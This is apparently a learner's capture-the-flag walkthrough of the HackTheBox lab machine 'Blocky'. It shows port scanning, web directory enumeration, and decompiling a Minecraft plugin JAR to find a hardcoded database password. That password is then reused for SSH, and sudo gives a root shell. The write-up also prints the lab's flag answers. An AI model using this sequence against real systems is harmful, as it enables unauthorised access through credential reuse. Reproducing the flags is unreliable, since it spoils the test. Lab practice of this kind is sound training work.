>[!tldr] Blocky is fairly simple overall, and was based on a real-world machine. It demonstrates the risks of bad password practices as well as exposing internal files on a public facing system. On top of this, it exposes a massive potential attack vector: Minecraft. Tens of thousands of servers exist that are publicly accessible, with the vast majority being set up and configured by young and inexperienced system administrators.

---
# Guided Mode

## Task 1. `What is the name of the FTP software running on Blocky?`
1. From a `rustscan` `-sCV` scan we don't get much info on the service
```shell
❯ rustscan --ulimit 5000 -a 10.129.111.100 -p 21,22,80,25565 -- -Pn -sCV
<SNIP>
PORT      STATE SERVICE   REASON  VERSION
21/tcp    open  ftp?      syn-ack
<SNIP>
```
2. So we have to use `nmap` directly
```shell
❯ nmap -sCV 10.129.111.172 -p21
<SNIP>

PORT   STATE SERVICE    VERSION
21/tcp open  tcpwrapped
```
- Though this isn't the answer either
- *I couldn't get the answer even by replicating the walkthrough...*
- **Task 1:** `proftpd`
## Task 2. `What username is given by enumerating the website?`
1. From reading through the website there are a few RSS files under **Meta** section. Inside the files there is a "Creator" names `Notch`
	- **Task 2:** `Notch`

## Task 3. `What relative path on the webserver offers two JAR files for download?`
1. To find the path I used `gobuster`
```shell
❯ gobuster dir -u http://blocky.htb/ -w ~/Tools/SecLists-2026.1/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://blocky.htb/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /home/gurt/Tools/SecLists-2026.1/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-big.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
wiki                 (Status: 301) [Size: 307] [--> http://blocky.htb/wiki/]
wp-content           (Status: 301) [Size: 313] [--> http://blocky.htb/wp-content/]
plugins              (Status: 301) [Size: 310] [--> http://blocky.htb/plugins/]
<SNIP>
```

2. Clicking on the links bring you to pages with nothing, until you click `http://blocky.htb/plugins/`. Here we find the two jar files to download. 
	1. **Task 3:** `/plugins`

## Task 4. `What password is present in the BlockCore.jar file?`
1. Reading `BlockCore.jar` was a bit tricky since I haven't opened a jar file before
	1. First, you have to `unzip BlockCore.jar` 
	2. Then we can make a file readable with `jad`
```shell
❯ jad com/myfirstplugin/BlockyCore.class
Parsing com/myfirstplugin/BlockyCore.class...The class file version is 52.0 (only 45.3, 46.0 and 47.0 are supported)
 Generating BlockyCore.jad
```
- Now we can read the file it created
```shell
❯ cat BlockyCore.jad
<SNIP>
public class BlockyCore
{

    public BlockyCore()
    {
        sqlHost = "localhost";
        sqlUser = "root";
        sqlPass = "8YsqfCTnvxAUeduzjNSXe22";
    }
```
- **Task 4:** `8YsqfCTnvxAUeduzjNSXe22`

## User Flag

1. After a few attempts, I found that you can `ssh` in with credentials `notch`:`8YsqfCTnvxAUeduzjNSXe22`. Which we both found previously
```shell
❯ ssh notch@10.129.111.172
<SNIP>
notch@Blocky:~$cat /homenotch/user.txt
f7c1bebfb59bbd4eada52243bd7f5b86
```
- **User Flag:** `f7c1bebfb59bbd4eada52243bd7f5b86`

## Task 6. `Is notch able to run sudo -i and get a shell as root?`
1. By running `sudo -i` I learned that the command gives notch root.
```shell
notch@Blocky:~$ sudo -i
root@Blocky:~# ls
root.txt
root@Blocky:~# cat root.txt
acf568a9b0e308676e72902c80194e0a
```
- **Task 6:** `yes`

## Root Flag
1. We just `cat` the flag to read it
```shell
root@Blocky:~# cat root.txt
acf568a9b0e308676e72902c80194e0a
```
